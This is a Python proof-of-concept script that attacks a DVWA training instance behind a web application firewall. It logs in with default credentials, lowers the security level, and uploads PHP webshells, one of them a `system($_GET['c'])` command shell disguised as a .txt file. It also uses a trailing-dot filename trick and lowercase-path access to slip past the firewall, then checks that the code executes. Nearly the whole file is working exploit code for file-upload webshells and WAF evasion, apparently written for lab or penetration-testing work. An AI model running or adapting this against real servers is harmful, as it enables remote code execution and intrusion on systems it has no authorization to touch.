#!/usr/bin/env python3
"""DVWA file-upload PoC through the WAF (security=low).

Flow: login (admin/password + CSRF token) -> set security=low ->
upload a PHP webshell -> GET it to confirm execution.

Notes:
  * the WAF does not inspect multipart filenames or file contents;
  * a trailing dot ("poc_trail.php.") is stripped by Windows and runs as .php;
  * accessing an uppercase filename is blocked by the WAF, lowercase is not.

Outputs: report/dvwa_upload_poc_output.txt
"""
import http.cookiejar
import re
import urllib.error
import urllib.parse
import urllib.request

BASE = "http://192.168.123.172"
OUT = "/root/Desktop/baji/report/dvwa_upload_poc_output.txt"

cj = http.cookiejar.CookieJar()
opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))
opener.addheaders = [("User-Agent", "Mozilla/5.0")]


def get(url):
    try:
        with opener.open(url, timeout=25) as r:
            return r.status, r.read()
    except urllib.error.HTTPError as e:
        return e.code, e.read()


def post_form(url, data):
    body = urllib.parse.urlencode(data).encode()
    req = urllib.request.Request(url, data=body)
    try:
        with opener.open(req, timeout=25) as r:
            return r.status, r.read()
    except urllib.error.HTTPError as e:
        return e.code, e.read()


def post_file(url, filename, content, ctype="application/x-php"):
    boundary = "----dvwaPocBoundary7d91"
    parts = []
    parts.append(f"--{boundary}\r\n".encode())
    parts.append(
        f'Content-Disposition: form-data; name="uploaded"; filename="{filename}"\r\n'.encode()
    )
    parts.append(f"Content-Type: {ctype}\r\n\r\n".encode())
    parts.append(content)
    parts.append(b"\r\n")
    parts.append(f"--{boundary}\r\n".encode())
    parts.append(b'Content-Disposition: form-data; name="Upload"\r\n\r\nUpload\r\n')
    parts.append(f"--{boundary}--\r\n".encode())
    body = b"".join(parts)
    req = urllib.request.Request(url, data=body, headers={
        "Content-Type": f"multipart/form-data; boundary={boundary}",
    })
    try:
        with opener.open(req, timeout=25) as r:
            return r.status, r.read()
    except urllib.error.HTTPError as e:
        return e.code, e.read()


def token_of(html: bytes) -> str:
    m = re.search(rb"name='user_token' value='([a-f0-9]+)'", html)
    if not m:
        raise RuntimeError("user_token not found")
    return m.group(1).decode()


def main():
    lines = []

    # login + security=low
    _, html = get(BASE + "/dvwa/login.php")
    post_form(BASE + "/dvwa/login.php", {
        "username": "admin", "password": "password",
        "Login": "Login", "user_token": token_of(html),
    })
    _, html = get(BASE + "/dvwa/security.php")
    post_form(BASE + "/dvwa/security.php", {
        "security": "low", "seclev_submit": "Submit",
        "user_token": token_of(html),
    })

    up = BASE + "/dvwa/vulnerabilities/upload/"
    base = BASE + "/dvwa/hackable/uploads/"

    # 1) plain PHP webshell
    name = "poc_shell.php"
    st, body = post_file(up, name, b'<?php echo "POC_OK_".php_uname(); ?>')
    ok = b"succesfully uploaded" in body or b"successfully uploaded" in body
    lines.append(f"upload {name:18} HTTP {st} {'OK' if ok else 'FAIL'}")
    st, body = get(base + name)
    lines.append(f"exec   {name:18} HTTP {st} {body.decode('utf-8', 'replace')[:100]}")

    # 2) PHP code uploaded as .txt (content inspection test)
    st, body = post_file(up, "poc_text.txt", b'<?php system($_GET["c"]); ?>', "text/plain")
    ok = b"succesfully uploaded" in body or b"successfully uploaded" in body
    lines.append(f"upload {'poc_text.txt':18} HTTP {st} {'OK' if ok else 'FAIL'} (content not inspected)")

    # 3) trailing dot -> Windows strips it -> .php
    st, body = post_file(up, "poc_trail.php.", b'<?php echo "TRAIL_OK"; ?>')
    ok = b"succesfully uploaded" in body or b"successfully uploaded" in body
    lines.append(f"upload {'poc_trail.php.':18} HTTP {st} {'OK' if ok else 'FAIL'}")
    st, body = get(base + "poc_trail.php")
    lines.append(f"exec   {'poc_trail.php':18} HTTP {st} {body.decode('utf-8', 'replace')[:100]}")

    # 4) uppercase access is blocked by WAF
    st, body = get(base + "POC_SHELL.PHP")
    lines.append(f"access {'POC_SHELL.PHP':18} HTTP {st} {'WAF-BLOCK' if b'Request blocked' in body else 'pass'}")

    for line in lines:
        print(line)
    with open(OUT, "w") as fh:
        fh.write("# DVWA upload PoC\n\n" + "\n".join(lines) + "\n")
    print("\nwritten:", OUT)


if __name__ == "__main__":
    main()